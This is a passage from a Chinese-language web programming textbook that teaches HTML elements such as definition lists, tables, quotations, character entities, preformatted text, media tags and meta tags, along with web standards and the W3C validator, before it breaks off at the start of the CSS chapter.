| 语法 | `<dl> <dt>content</dt> <dd>content</dd> ... <dt>content</dt> <dd>content</dd> </dl>` | `<dt>content</dt>` | `<dd>content</dd>` |

定义列表是指每个项目都有两部分的列表：一个名称和与该名称关联的值。定义列表适合表示两个信息密切相关的项目，例如单词及其定义列表、主题及其描述列表，或人名和电话号码列表。如果你熟悉编程中映射（有时称为字典、哈希表或关联数组）的概念，那么定义列表类似于映射，其中键是术语，值是定义。

整个定义列表由 dl 元素表示。名称由 dt 元素指定（“definition term”的缩写），值由 dd 元素指定（“definition description”的缩写）。这三者都是块级元素。示例 2.24 显示了一个定义列表及其在浏览器中的呈现效果。






## 示例 2.24 定义列表

<p>进食者类别：</p>
<dl>
<dt>Carnivores</dt>
<dd>Eats meat</dd>
<dt>Vegetarian</dt>
<dd>Does not eat meat</dd>
<dt>Omnivores</dt>
<dd>Eats both plants and animals</dd>
<dt>Hamburgeretarian</dt>
<dd>Eats only hamburgers</dd>
</dl>

- 进食者类别：
- Carnivores
- Eats meat
- Vegetarian
- Does not eat meat
- Omnivores
- Eats both plants and animals
- Hamburgeretarian
- Eats only hamburgers

### 2.2.2 表格

| 元素 | table | tr | td | th | caption |
|---|---|---|---|---|---|
| 描述 | 表格（块级） | 行 | 单元格（列） | 标题 | 表格标题 |
| 语法 | `<table> <caption>content</caption> <tr><th>column title</th>...</tr> <tr><td>content</td>...</tr> ... <tr><td>content</td>...</tr> </table>` | | | |

## 表 2.4 HTML 表格标签

`table`、`tr` 和 `td` 元素用于显示表格信息。例如，学生的课程表、关于国家的事实表、调查结果或食品营养信息，这些信息集合通常最适合用表格表示。在 HTML 中创建表格时，我们首先使用 `table` 元素（块级元素）来声明表格。在 table 元素中嵌套有一组 `tr`（“表格行”）元素，表示表格的行。在每个 `tr` 元素中，有一组 `td`（“表格数据”）元素，用于包装每个表格单元格的实际数据。所有位于每行 `td` 列表相同位置的 `td` 元素构成一列。默认情况下，`td` 元素的内容左对齐。示例 2.25 展示了一个 HTML 表格。

通常你希望为表格中的列和/或行添加标题，以便读者知道每个列和/或行包含什么信息。`th` 标签用于为列或行（或两者）创建标题。默认情况下，使用 `th` 标签创建的单元格加粗并居中。示例 2.25 使用 `th` 标签为表格的列添加标签。你可能还希望为整个表格添加标签。为此，可以使用 `caption` 元素，它位于开始 table 标签之后。默认情况下，`caption` 元素的内容居中显示在表格上方。示例 2.25 创建了一个内容为“国家信息”的表格。`table`、`tr` 和 `td` 元素是创建表格所必需的，但标签元素（即 `th` 和 `caption`）是可选的。

```
<table>
<caption>Nation Information</caption>
<tr>
<th>Country</th>
<th>Happiness Rankings</th>
<th>Life Expectancy</th>
<th>GDP per Capita</th>
</tr>
<tr><td>Denmark</td><td>1</td><td>77.8 years</td><td>$34,600</td></tr>
<tr><td>Bahamas</td><td>5</td><td>65.6 years</td><td>$20,200</td></tr>
<tr><td>Bhutan</td><td>8</td><td>55 years</td><td>$1,400</td></tr>
</table>
```

| 国家 | 幸福排名 | 预期寿命 | 人均 GDP |
|---|---|---|---|
| 丹麦 | 1 | 77.8 岁 | $34,600 |
| 巴哈马 | 5 | 65.6 岁 | $20,200 |
| 不丹 | 8 | 55 岁 | $1,400 |

## 示例 2.25 表格

表格单元格可以跨越多个列或行。`colspan` 属性指示单元格应占据多少列，`rowspan` 属性指示其应占据多少行。表 2.5 给出了 `colspan` 和 `rowspan` 属性的语法，示例 2.26 展示了它们的用法，用于按大洲和工业化水平（即发达国家或发展中国家）对国家进行分类。当你使用带有 `colspan` 或 `rowspan` 的单元格时，应在受影响的其他行或列中放置更少的 `td` 以解释此情况。例如，关于发达国家的信息行只有四个 `td`，因为上面的 `th` 标题跨越了这些行。

| 元素 | td, th |
|---|---|
| 描述 | 表格数据单元格或表格标题单元格（可跨越多行/多列） |
| 示例 | `<td rowspan="rows" colspan="columns"> content </td>` |

## 表 2.5 表格单元格行/列跨越

```
<table border="1">
<caption>Nation Information</caption>
<tr>
<th>Country</th>
<th>Happiness Ranking</th>
<th>Life Expectancy</th>
<th>GDP per Capita</th>
</tr>
<tr>
<th colspan="4">North America</th>
</tr>
<tr>
<td rowspan="2">Developing</td>
<td>Bahamas</td>
<td>5</td>
<td>65.6 years</td>
<td>$20,200</td>
</tr>
<tr>
<td>Canada</td>
<td>8</td>
<td>80.4 years</td>
<td>$38,200</td>
</tr>
<tr>
<td>Developed</td>
<td>United States</td>
<td>17</td>
<td>78.1 years</td>
<td>$45,800</td>
</tr>
</table>
```

| | 国家 | 幸福排名 | 预期寿命 | 人均 GDP |
|---|---|---|---|---|
| | 北美洲 | | | |
| 发展中国家 | 巴哈马 | 5 | 65.6 岁 | $20,200 |
| | 加拿大 | 8 | 80.4 岁 | $38,200 |
| 发达国家 | 美国 | 17 | 78.1 岁 | $45,800 |

## 示例 2.26 colspan 和 rowspan 属性

示例 2.26 在 table 元素上使用 `border` 属性来显示表格周围的边框。我们在此处使用 `border` 属性是为了更清晰地说明 `colspan` 和 `rowspan` 的工作原理，不过，在下一章中，我们将探讨使用边框、颜色和字体来设置表格样式的更好方法。

![](img/b9238616310716971170a44e5b96fc70_52_0.png)

网络最初诞生于学术目的，并不要求网页内容排版精美。因此，在 90 年代，实现网格式布局比使用表格更好的方法并不多。随着互联网的发展，越来越多的网页是为欣赏良好布局的普通人编写的。90 年代末，W3C 创建了一种名为 CSS 的语言，专门用于网页的样式和布局。然而，许多编写糟糕的页面仍然使用表格来布局内容。

除了使用表格进行布局已严重过时这一事实之外，还有许多其他理由不使用表格进行布局，包括速度和缺乏灵活性。也许不使用表格进行布局的最重要原因是，table 标签带有语义含义：这意味着其中的内容是一个数据表。显然，如果你只是使用 table 标签以某种视觉方式在网页中放置内容，情况并非如此。

因此，与其停留在上个世纪使用表格来布局网页，不如等到本教程后面部分，我们将在那里教你使用 CSS 进行页面布局的更强大方法。

### 2.2.3 引用

有两个元素用于表示引用：`q`（用于短行内引用）和 `blockquote`（用于较长的块引用）。我们将在以下部分中对它们进行考察。

### 行内引用 (q)

| 元素 | q |
| :--- | :--- |
| 描述 | 短引用（行内） |
| 语法 | `<q>content</q>` |

`q` 元素是一个行内元素，用于表示出现在段落、句子或短语中的简短引用。使用 `q` 元素时，不需要在内容周围添加任何引号；浏览器应自动显示引号。示例 2.27 演示了 `q` 元素。

```
`<p>
Quoth the Raven, <q>Nevermore.</q>
</p>`
```

乌鸦说：“永不复还。”

示例 2.27 行内引用

Internet Explorer 不遵循 Web 标准，也不会自动呈现引号。要显示引号，你必须自己添加。

### 块引用 (blockquote)

| 元素 | blockquote |
| :--- | :--- |
| 描述 | 长引用（块级） |
| 语法 | `<blockquote> content </blockquote>` |

`blockquote` 元素是一个块级元素，用于表示构成一个或多个完整段落的冗长引用，或其他不适合行内包含的引用。`blockquote` 元素不会自动呈现引号，而是通常呈现为缩进文本。示例 2.28 演示了 `blockquote` 元素。

放入 `blockquote` 元素中的任何内容都必须嵌套在块级元素内，例如段落或标题。换句话说，以下不是合法的 HTML 代码：

```
`<blockquote>
hello
</blockquote>`
```

```
<p>
On June 12th, 1987 Ronald Reagan challenged
Mikhail Gorbachev to tear down the Berlin Wall,
</p>
```

```
<blockquote>
<p>
General Secretary Gorbachev, if you seek peace, if
you seek prosperity for the Soviet Union and Eastern
Europe, if you seek liberalization: Come here to
this gate! Mr. Gorbachev, open this gate!
Mr. Gorbachev, tear down this wall!
</p>
</blockquote>
```

1987 年 6 月 12 日，罗纳德·里根挑战米哈伊尔·戈尔巴乔夫拆除柏林墙。戈尔巴乔夫总书记：如果你寻求和平，如果你寻求苏联和东欧的繁荣；如果你寻求自由化：来这扇门前！戈尔巴乔夫先生：打开这扇门！戈尔巴乔夫先生：拆除这堵墙！

## 示例 2.28 块引用

许多新手 Web 程序员使用 `blockquote` 元素作为缩进文本的手段。但请记住，HTML 标签应根据其实际内容来选择，而不是根据你希望内容呈现的方式（那是 CSS 的工作，我们很快就会学习）。如果你使用 `blockquote` 来缩进非引用文本，那么你使用该标签不当。在下一章中，我们将看到如何使用 CSS margin 属性来缩进。

![](img/b9238616310716971170a44e5b96fc70_54_0.png)

**别当新手**
不要使用 blockquote 来缩进文本

### 2.2.4 预格式化文本

你可能曾好奇，如何编写一篇关于编写网页的网页？如果你的页面提到 `p` 标签，并在 HTML 文档中写入 `<p>`，它将开始一个新段落，而不是在页面上实际显示文本 `<p>`。同样，如果你展示一段跨越多行的长源代码，浏览器会破坏其格式，因为浏览器会将所有空白折叠为一个空格。在以下部分中，我们将讨论一些用于显示特殊字符和源代码的元素和实体。

## 字符实体引用

通常，要在网页上显示一个字符，你只需在键盘上输入它即可。但是，有许多字符和符号可能不在你的键盘上；你可以在页面中使用一种称为 _字符实体引用_ 的特殊符号来显示这些字符之一。字符实体引用显示的一些字符包括：

**实体引用**
一种用于在网页中表示复杂字符的特殊序列，例如 ™ 或 €。

- 带重音符号或其他装饰的字母（例如，ñ, õ, å）
- 标点字符（例如，ç, $, ¢）
- 货币字符（例如，£, €, ¥）
- 数学符号（例如，Σ, ∫, f, ∞）
- 形状和箭头（例如，★, ↑, ↓）




此外，有几个HTML字符必须使用字符实体，以便它们在网页上正确显示且不会被浏览器解释。这些包括：

- 空格（HTML中空格组会被折叠）
- 小于号（开始一个HTML标签）
- 大于号（结束一个HTML标签）
- 和号（开始一个字符实体）

指定字符实体引用有两种方式：使用实体名称或实体编号。实体名称使用以下语法：

```
&EntityName;
```

实体编号使用以下语法：

```
&#UnicodeNumber;
```

字符实体引用区分大小写。表2.6列出了一些最常用的实体。在互联网上有许多完整的字符实体引用列表。本章的参考资料部分链接到其中一个列表。

示例2.29展示了一个HTML片段，它使用多个字符实体来编码页面上要显示的一段HTML代码。

### 表 2.6 常用字符实体引用

| 字符 | 描述 | 实体名称/# |
| :--- | :--- | :--- |
| & | 和号 | &amp; |
| < | 小于号 | &lt; |
| > | 大于号 | &gt; |
| " | 引号 | &quot; |
| © | 版权符号 | &copy; |
| ° | 度数符号 | &deg; |
| | 不间断空格 | &nbsp; |
| ♥ | 心形符号 | &hearts; |
| ¿ | 问叹号 | &#8253; |

### 示例 2.29 字符实体引用

```
<p>
To search for a popular name, use this HTML code: <br />
&lt;a href=&quot;http://www.google.com/search?q=jessica &quot; &amp;ie=utf-8&quot;&gt;Search for Jessica&lt;/a&gt;
</p>
```

要搜索一个常用名称，请使用以下HTML代码：

```
<a href="http://google.com/search?q=jessica&ie=utf-8">Search for Jessica</a>
```

### 计算机代码（code）

| 元素 | code |
|---|---|
| 描述 | 计算机代码（内联） |
| 语法 | `<code>content</code>` |

code元素是一个内联元素，用于指定一小段文本为计算机代码，例如一段Java或C语言代码、HTML元素名称或文件名。默认情况下，浏览器以等宽字体（所有字母宽度相同的字体）显示code元素的内容。code元素是内联元素，因此应包含在块级元素中。示例2.30演示了code元素。

```
<p>
The <code>System.out.println</code> method produces
console output in a Java program.
</p>
```

System.out.println方法在Java程序中生成控制台输出

### 示例 2.30 计算机代码

与其他元素一样，code元素内部的空白会被折叠为一个空格。因此，code元素仅适用于短代码片段，而不适用于空白有意义的长多行源代码。

### 预格式化文本（pre）

| 元素 | pre |
|---|---|
| 描述 | 预格式化文本（块） |
| 语法 | `<pre>
content
</pre>` |

我们已经多次看到，浏览器会将元素内容中任何跨度的空白折叠为一个空格。这通常有助于页面的可读性，但涉及计算机编程、诗歌、ASCII艺术及其他主题的页面通常需要显示精确空白有意义的预格式化文本。例如，当浏览器显示示例2.31中的诗歌时，空白会被压平，这可能不是诗人所想要的。

```
<p>
Roses are red
Violets are blue
All my base
Are belong to you
</p>
```

玫瑰是红色的 紫罗兰是蓝色的 我的基地 都属于你

### 示例 2.31 被压平的空白

pre元素是一个块级元素，与其他元素不同，它会完全按原样保留内容中的所有空白。对于字符间间距有意义的任何内容，都应使用pre块。默认情况下，在呈现pre元素内容时，浏览器保留所有空白，以等宽字体呈现文本，并禁用自动换行。pre元素中的文本可能会超出页面右侧边缘，从而需要出现水平滚动条。

```
<pre>
Check out this cool <em>ASCII peace sign</em>:
   .         .
    \       /
     \     /
      \   /
       \ /
        V
</pre>
```

看看这个酷炫的ASCII和平标志：

![](img/b9238616310716971170a44e5b96fc70_57_0.png)

### 示例 2.32 预格式化文本

示例2.32演示了pre元素。请注意，文本"ASCII peace sign"是斜体。虽然pre元素的内容是按原样呈现的，但内容仍被解释为HTML。pre块可以包含锚点、强调和图片等内联元素。

### 样式建议

![](img/b9238616310716971170a44e5b96fc70_57_1.png)

如果需要在网页中显示大量源代码示例，pre元素从外观角度通常能满足你的需求。pre元素中的文本以等宽字体显示，并保留空白。但有眼光的网页开发者在显示源代码时，不仅使用pre元素，还在其中嵌套code元素，如示例2.33所示。

```
<pre><code>
public static void main(String[] args) {
    System.out.println("Hello, world!");
}
</code></pre>
```

### 示例 2.33 同时使用pre和code

从视觉角度来看，code元素完全没有必要，也不会改变pre块中源代码的外观。但是，在那里放置code标签为内容提供了更多语义含义。它不仅仅是任意预格式化文本，而是源代码。

有人可能会争辩：“如果没有它看起来也很好，为什么要在pre内部使用code元素？”答案再次是，我们选择标签不仅仅基于它们在浏览器中的外观。我们选择它们是为了给内容赋予正确的语义含义，然后再考虑外观。内部code元素的另一个原因是，我们可以为页面上的所有源代码应用样式，而该样式不会影响页面中包含非源代码内容的其他pre块。

### 2.2.5 几种杂项元素

| 元素 | sup, sub | abbr |
|---|---|---|
| 描述 | 上标，下标（内联） | 缩写（内联） |
| 语法 | `<sup>content</sup>/<sub>content</sub>` | `<abbr title="long">short</abbr>` |

我们还想展示几个最后的内联元素，它们不太适合放入其他任何部分。sup和sub元素分别指定其文本应为上标（升高）或下标（降低），这对于数学和科学方程很有用。

abbr元素指定一个缩写。缩写形式成为<abbr>和</abbr>标签之间的内容，全称作为title属性放在开始标签中。缩写默认会带有虚线下划线，当用户将鼠标悬停在缩写上时，其全称会作为工具提示出现。

示例2.34演示了所有这些元素的用法，以及当用户将鼠标悬停在缩写PEMDAS上时它们在浏览器中的外观。

```
<p>
Don't forget to use the helpful acronym
<abbr title="Please Excuse My Dear Aunt Sally">PEMDAS</abbr>
to remember Java operator precedence!
</p>
```

```
<p>
The displacement of a body in motion is given by:
x<sub>t</sub> = v<sub>0</sub>t + .5at<sup>2</sup>
</p>
```

![](img/b9238616310716971170a44e5b96fc70_58_0.png)

### 示例 2.34 缩写、下标和上标

### 2.2.6 音频和视频

| 元素 | audio | video |
|---|---|---|
| 描述 | 音频文件播放（块） | 视频文件播放（块） |
| 语法 | `<audio src="URL"> text </audio>` | `<video width="width" height="height" src="URL"> text </video>` |

HTML5引入了两个名为audio和video的有用标签，以便更轻松地在网页中嵌入音频或视频资源。（在HTML5之前，此类内容是使用另一个名为object的标签嵌入的，该标签正确使用起来要麻烦得多。）这些标签仅在支持HTML5的较新版本的网页浏览器中有效，如果在旧浏览器中使用则无效。

audio标签嵌入存储在外部文件中的音频片段，例如WAV录音。不同的浏览器支持不同的音频格式，但大多数浏览器应支持最常见的音频文件类型，例如WAV和MP3。如果你希望该片段带有播放按钮和进度条


为用户播放，在目标元素上提供一个名为 controls 的属性。将属性值设置为 "controls" 以指示你确实希望控件出现。（HTML 对于类似开关或布尔 true/false 值的属性使用这种样式。）示例 2.35 演示了带有显示控件的音频标签。在此示例中，文件 wazzup.wav 需要位于给定 Web 服务器上网页所在的同一文件夹中（或者我们可以提供一个绝对 URL）。

```
<audio src="wazzup.wav" controls="controls"></audio>
```

![](img/b9238616310716971170a44e5b96fc70_59_0.png)

## 示例 2.35 使用音频标签嵌入声音片段

如果你希望片段在后台静默重复播放且没有任何可见外观（例如背景音乐的 MP3 歌曲），请考虑启用表 2.7 中显示的 autoplay 和 loop 属性。与 controls 属性一样，这些属性是标志，你可以通过将它们设置为等于自身来启用，例如 loop="loop"。

## 表 2.7 音频和视频标签共有的属性

| 名称 | 值 | 描述 |
|---|---|---|
| autoplay | "autoplay" | 导致片段立即开始播放，无需按播放 |
| controls | "controls" | 导致显示播放/暂停/停止等控件 |
| loop | "loop" | 导致片段在播放完毕后重新开始并再次播放 |
| src | URL | 要嵌入的多媒体文件的位置 |

## 表 2.8 视频标签的属性

| 名称 | 值 | 描述 |
|---|---|---|
| width | # 或 % | 视频的宽度（以像素或窗口百分比计） |
| height | # 或 % | 视频的高度（以像素或窗口百分比计） |
| muted | "muted" | 视频的声音是否应最初保持静音 |

视频标签与音频标签类似，只不过你可能希望提供 width 和 height 属性以指示视频的像素大小。表 2.8 中列出了一些可用于视频标签的其他属性，例如 muted；视频标签还可以使用与音频标签相同的所有属性，例如 loop 或 autoplay。示例 2.36 显示了一个简单的测试视频。

```
<video src="test.ogg" width="320" height="140" controls="controls"></video>
```

![](img/b9238616310716971170a44e5b96fc70_59_1.png)

## 示例 2.36 使用视频标签嵌入视频

## 多种媒体格式

并非每个操作系统和浏览器都支持相同的音频和视频格式。就本文撰写时而言，关于 HTML5 标准应正式支持哪些格式（如果有的话）存在重大争议。一些最常见的格式，例如 MP3 和 H.264（大多数蓝光视频光盘使用的格式）受专利限制，并非所有浏览器都可免费使用。其他格式，例如 Windows Media（Microsoft）、WebM（Google）和 AVC（Apple）与特定公司相关联，这使得竞争对手不太热衷于支持这些格式。有一些免费开放的格式，例如 Ogg Vorbis 和 Ogg Theora，但并非每个浏览器都选择支持它们，因为它们出于各种原因更偏好其他格式。因此，如果你在页面中嵌入特定的音频或视频文件，不能总是确定每个人的浏览器都能播放它。

你可以采用的折中方案是嵌入相同内容的多个版本。浏览器会查看可能格式的列表，并选择第一个它能播放的格式（如果有的话）。包含两三个最流行的格式，可以让每个用户的机器有相当大的机会至少播放其中一个。

要嵌入具有多种可能源格式的多媒体文件，而不是在 `audio` 或 `video` 标签上使用 `src` 属性，请在其中插入一个或多个 `source` 标签，每个标签指定一个可供选择播放的可能媒体文件。source 标签是一个自闭合标签，只需要一个 `src` 属性。你还可以在每个 source 上可选地提供一个 `type` 属性，指示文件的 MIME 类型。

示例 2.37 演示了嵌入以三种可能格式编码的视频：WebM、MP4 和 OGV。浏览器会先尝试 `.webm` 文件，然后是 `.mp4` 文件，然后是 `.ogv`，因为它们是按此顺序声明的。此示例当然要求网站作者将所有三个编码的视频文件放在网站上给定网页所在的同一文件夹中。

```html
<video controls="controls" width="800" height="600">
  <source src="nyan-cat.webm" />
  <source src="nyan-cat.mp4" />
  <source src="nyan-cat.ogv" type="video/ogg" />
</video>
```

## 示例 2.37 多个媒体文件源

创建音频/视频文件并将其转换为各种格式的主题超出了本教材的范围，但你可以通过搜索网络了解更多信息。有各种免费和非免费的工具，用于为网页创作和编码多媒体内容。

## 自我检查

- 5. `ul` 和 `ol` 元素有什么区别？
- 6. 哪些标签可以直接嵌套在 `table` 标签中？哪些标签可以直接嵌套在 `tr` 标签中？
- 7. 你会使用什么 HTML 代码来使页面显示以下内容：
   今天的 HTML 课程：
   在页面中放置 <，在 HTML 中写 &lt;。
   要显示 &，请使用 &amp; 代替。
- 8. 你可以使用哪个元素（或哪些元素）来尊重一段文本中的空白（例如一段编程代码）？

### 2.3 Web 标准

术语 _Web 标准_ 描述了针对万维网各个方面的一组正式标准和技术规范的总称。该术语通常与以支持一套标准化最佳实践的方式设计和开发网站相关联。

Web 标准包括由万维网联盟（W3C）、互联网工程任务组（IETF）、国际标准化组织（ISO）、ECMA 国际、Unicode 联盟以及其他组织发布的建议。这些建议描述了 HTML、SVG、CSS、脚本语言 ECMAScript（又称 JavaScript）、文档对象模型以及其他几种语言和工具的标准语法、语义和建议用法。

当网页符合 Web 标准时，它在所有各种语言（如 HTML、CSS 和 JavaScript）中都具有有效内容。符合标准的代码还应满足无障碍和语义指南。

### 2.3.1 为什么要遵循 Web 标准？

和许多其他 Web 开发者一样，我们认为遵循 Web 标准非常重要。本教材中的所有文档（除那些专门用于演示错误的文档外）都尽可能符合 Web 标准。

但遗憾的是，网络上有很多页面并未完美遵循 Web 标准。它们包含无效语法、仅在特定浏览器中工作的非标准标签，以及标准要求但缺失的标签或信息（例如 img 元素上的 alt 属性）。事实上，多个“所见即所得”（WYSIWYG）HTML 编辑器生成的网页公然违反标准。

在许多情况下，正如我们已经看到的，浏览器仍会很高兴地渲染这些无效页面。编写无效页面甚至可能更容易，因为这可能省去你输入额外属性或标签的麻烦。因此，你可能会问：“既然页面在我的浏览器中看起来已经没问题，为什么我要费心遵循 Web 标准？”

仅仅因为它在你的浏览器中看起来正确，并不意味着它在其他人那里也会看起来正确。符合标准的页面在各种浏览器中正确渲染的可能性要大得多。即使它今天看起来正确，明天可能就不对了。浏览器目前用来尝试显示无效页面的怪癖并不能保证永远存在，不应依赖。符合标准的页面更具未来兼容性，并且多年后仍有可能看起来正确。

符合标准的页面通常更容易被搜索引擎检查，这增加了你的页面在相关关键词的搜索引擎结果中靠前显示的可能性。符合标准的页面对残障用户也更友好，从而扩大了页面的受众。

页面还可以进行验证，这意味着可以检查其代码以确保其符合标准。这提供了一个良好的健全性检查，以确保你的 Web 内容中没有重大语法错误。

### 2.3.2 W3C HTML 验证器

许多计算机编程语言都有一个称为 _编译器_ 或 _解释器_ 的应用程序，可用于验证程序的语法是否有效。浏览器充当 HTML 的解释器，但浏览器并未提供关于页面或其样式是否有效的太多信息。正如我们所见，某些错误会导致页面在屏幕上的显示不正确。但许多错误不会，因为许多浏览器会尽力接受并纠正无效的 HTML 代码。

幸运的是，W3C 为 HTML 和其他语言提供验证服务，你可以使用这些服务来确保语法正确。W3C HTML _验证器_ 位于 http://validator.w3.org/，是一个 Web



用于检查您的 HTML 代码是否符合官方 W3C 规范的网站。验证器是运行您创建的文档和样式的绝佳工具，因为它可以让您快速查找并修复网页中的问题。验证器可以检测并提供修复提示的常见错误包括格式错误的元素、未闭合的标签、嵌套错误的元素以及已弃用的元素和属性等。

验证器允许您以三种方式提交代码进行验证：

- 向验证器提供互联网上 HTML 文件的 URL，
- 从硬盘上传 HTML 文件，或
- 复制并粘贴要验证的 HTML 代码。

![](img/b9238616310716971170a44e5b96fc70_62_0.png)

图 2.4 W3C HTML 验证器输出

验证器的输出如图 2.4 所示。关于输出需要注意的一点是，代码中的一个错误通常会在验证器中级联为许多错误的列表。您应该始终先查看第一个错误，修复它，然后重新运行验证器。例如，当我们最初在本章的 HTML 版本上运行验证器时，它列出了 297 个错误！然而，所有这些错误都是由大约十几个总错误引起的，其中大多数是诸如缺少 </p> 或 </li> 标签等小错误。

如果您的页面已发布到互联网，将代码发送到验证器的另一种方法是在您创建的任何页面上添加一个链接，单击该链接将在该页面上运行 W3C 验证器。此链接应指向 URL http://validator.w3.org/check/referer。此类链接如示例 2.38 所示。

```html
<p>
<a href="http://validator.w3.org/check/referer">Validate this page</a>
</p>
```

示例 2.38 W3C HTML 验证器链接

我们在与本教材相关的许多页面上放置此类链接，以表示我们对标准合规网站的支持。（希望我们的页面不包含任何错误！）

验证器比浏览器更挑剔，浏览器可能会正确呈现错误的 HTML。但通过遵循标准，您可以确保页面在任何合规浏览器中都能正确呈现。因此，我们建议您在任何专业或课堂环境中使用的页面上运行验证器。

### 2.3.3 网页元数据

| 元素 | meta |
| :--- | :--- |
| 描述 | 关于您页面的元数据（放置在 head 部分） |
| 语法 | `<meta charset="value" />`<br>`<meta name="name" content="value" />`<br>`<meta http-equiv="name" content="value" />` |

元数据是关于数据的数据。在网页的情况下，有时将一些描述页面本身的信息放在页面内很有用。例如，您可能希望描述页面，以便搜索引擎在索引时更容易了解如何编目您的页面。或者，您可能正在向 Dreamweaver 或 FrontPage 等网页编辑软件提供关于页面的其他信息。或者，您可能希望通知用户的浏览器页面已移动到新位置。所有这些都通过在页面的 head 部分放置 meta 标签来完成。

`<meta name="description" content="UM CSE 154 course web site." />`<br>`<meta name="keywords" content="web programming, HTML, CSS, PHP" />`

meta 标签可以根据其 name 或 http-equiv 属性携带各种不同的信息。meta 标签的另一种常见用法是使用 charset 属性来指示编写页面所使用的字符编码，这有助于页面更好地为国际用户工作。在我们的所有页面上，我们都将 charset 设置为 "utf-8"，这是灵活 Unicode 标准编码的一个变体。以下是属性的最常见值及其含义：

| 名称 | 值 | 描述 |
| :--- | :--- | :--- |
| charset | utf-8, ... | 页面使用的国际字符集 |
| name | author | 页面作者的姓名 |
| | description | 描述页面的内容；用作 Google "snippet" |
| | keywords | 向搜索引擎建议本站点的关键字 |
| | generator | 用于创建此页面的软件 |
| | revised | 页面上次更新的日期 |
| http-equiv | content-type | 页面中保存的数据的 MIME 类型 |
| | expires | 页面内容将过期的日期 |
| | refresh | 浏览器应重定向的时间和/或 URL |

为了使页面成为有效的 HTML，您并不严格需要任何 meta 标签，并且 meta 标签在浏览器中没有外观。但是，在编写专业且 W3C 合规的页面时，它们非常有用。W3C 验证器使用 meta content-type 标签来了解页面的字符编码。如果没有此标签，您可能会从验证器获得 "暂时有效" 警告。

像 Google 这样的搜索引擎还会使用您的 meta description 标签的内容作为搜索结果中显示的短 "snippet" 文本，并将页面标题作为主搜索链接文本。如果您想要更多点击量，能够影响搜索引擎显示您的页面的方式非常强大！本教材的一位作者之前出版过一本 Java 书，示例 2.39 显示了他 Java 书网站的实际页面标题。图 2.5 显示了 meta 标签如何出现在实际的 Google 搜索结果中。

```html
<!DOCTYPE html>
<html>
<head>
<title>Building Java Programs: A Back to Basics Approach,
by Stuart Reges and Marty Stepp</title>
<meta charset="utf-8" />
<meta name="description" content="Authors' web site for Building Java
Programs, a textbook designed for use in a first course in computer science." />
<meta name="keywords" content="web programming, HTML, CSS, PHP" />
</head>
<body>
...
</body>
</html>
```

示例 2.39 带有 meta 标签的网页

![](img/b9238616310716971170a44e5b96fc70_64_0.png)

图 2.5 使用元数据作为 "snippet" 的 Google 搜索结果

meta 标签的另一个实用用途是在页面移动时重定向浏览器。为此，请使用一个 name 为 refresh、content 为刷新前延迟秒数的 meta 标签，后跟分号，后跟 url= 和浏览器应重定向到的新 URL。您可以使用 0 秒的延迟进行立即重定向。例如，如果您的页面已移动到 URL http://www.example.com/foo.html，您将使用以下标签：

```html
<meta http-equiv="refresh" content="5;url=http://www.example.com/foo.html" />
```

## 自我检查

- 9. 什么是 Web 标准？为什么应该遵循它们？
- 10. Google 的首页使用合规的 HTML 吗？如果不使用，它有多少个错误？
- 11. 选择三个网站，使用 HTML 验证器查看它们是否符合 W3C 标准。
- 12. meta 标签的三种用途是什么？哪个 meta 标签用于搜索引擎 "snippet"？
- 13. 许多 HTML 编辑程序（如 Dreamweaver 或 Microsoft FrontPage）会在您使用它们创建的文档中插入 meta generator 标签，例如：
  `<meta name="generator" content="Microsoft FrontPage 6.0" />`

  您认为他们为什么要这样做，尽管 meta 标签在页面上不可见？

## 章节摘要

- 超文本标记语言（HTML）是描述网页内容的语言。HTML5 是 HTML 的较新版本，为现代 Web 提供了更多功能。
- HTML 由元素组成。元素由文本、描述文本的标签和属性组成。一些常见的 HTML 元素用于段落、标题、链接、图像和列表。
- 元素分为块级或行内。块级元素在浏览器中显示不同；每个元素在页面上都有自己的水平和垂直空间。
- HTML 元素应根据内容而非在浏览器中的外观来选择。
- W3C HTML 验证器检查代码的语法。

## 参考文献

- 所有 HTML 标签列表: http://www.w3schools.com/tags/default.asp
- 哪些元素可以嵌套在其他元素内: http://www.cs.tut.fi/~jkorpela/html/nesting.html
- HTML 字符实体列表: http://www.w3schools.com/tags/ref_entities.asp
- W3C HTML 5 规范: http://www.w3.org/TR/html5/
- W3C HTML 5 元素参考: http://www.w3.org/wiki/HTML5/Elements
- HTML5/HTML 之间的差异: http://www.w3.org/TR/html5-diff/
- HTML 4.01 规范: http://www.w3.org/TR/html401
- 原始 HTML 提案: http://www.w3.org/MarkUp/draft-ietf-iiir-html-01.txt
- W3C HTML 验证器: http://validator.w3.org/
- 维基百科 - HTML5: http://en.wikipedia.org/wiki/HTML5
- HTML5 音频现状: www.phoboslab.org/log/2011/03/the-state-of-html5-audio
- HTML5 视频现状: http://www.longtailvideo.com/html5/
- 维基百科 - Web 标准: http://en.wikipedia.org/wiki/Web_standards





# 第 3 章 用于样式设计的 CSS

![](img/b9238616310716971170a44e5b96fc70_66_0.png)

## 简介

我们将继续学习基本的 Web 编程，学习用于样式设计网页的核心语言：层叠样式表（CSS）。虽然 HTML 描述了页面的内容，例如标题、段落、图像和列表，但 CSS 描述了这些内容的呈现方式，例如颜色、字体和对齐方式。

最初，网页不使用 CSS，而是使用 HTML 格式标签来指示文本应为粗体、红色、不同字体等。但这模糊了 HTML 语言的预期用途，即描述文档及其内容，而不是描述格式和外观。CSS 让你编写页面，使其内容与内容在 Web 浏览器中应呈现的方式之间有清晰的分离。

本章之后，我们将讨论一个名为“案例研究”的较大示例。这个案例研究将是一个关于前往各种遥远土地的旅行博客。在创建此页面时，我们将应用本章和 HTML 章中的许多概念。

- 章节大纲
- 3.1 基础 CSS
- 3.1.1 历史
- 3.1.2 CSS 语法
- 3.1.3 将 CSS 应用于网页
- 3.1.4 颜色属性
- 3.1.5 CSS 注释
- 3.2 CSS 属性
- 3.2.1 字体属性
- 3.2.2 文本属性
- 3.2.3 背景属性
- 3.2.4 列表属性
- 3.2.5 表格属性
- 3.3 更多 CSS 语法
- 3.3.1 样式继承与冲突
- 3.3.2 ID 和 ID 选择器
- 3.3.3 类和类选择器
- 3.3.4 伪类选择器
- 3.3.5 W3C CSS 验证器
- 3.4 案例研究：旅行者时报
- 3.4.1 HTML 内容
- 3.4.2 字体和颜色
- 3.4.3 文本和列表
- 3.4.4 使用 ID 和类定位元素
- 3.4.5 最终文件内容

## 3.1 基础 CSS

最初，网页通过使用格式化元素和属性来提供布局、字体和颜色等格式信息。示例 3.1 说明了这种过时的技术。

```
<p>
<font face="Comic Sans MS">Welcome to Greasy Joe's!</font>
<br />
You will <b>never, <i>ever, <u>EVER</u></i></i></b> beat
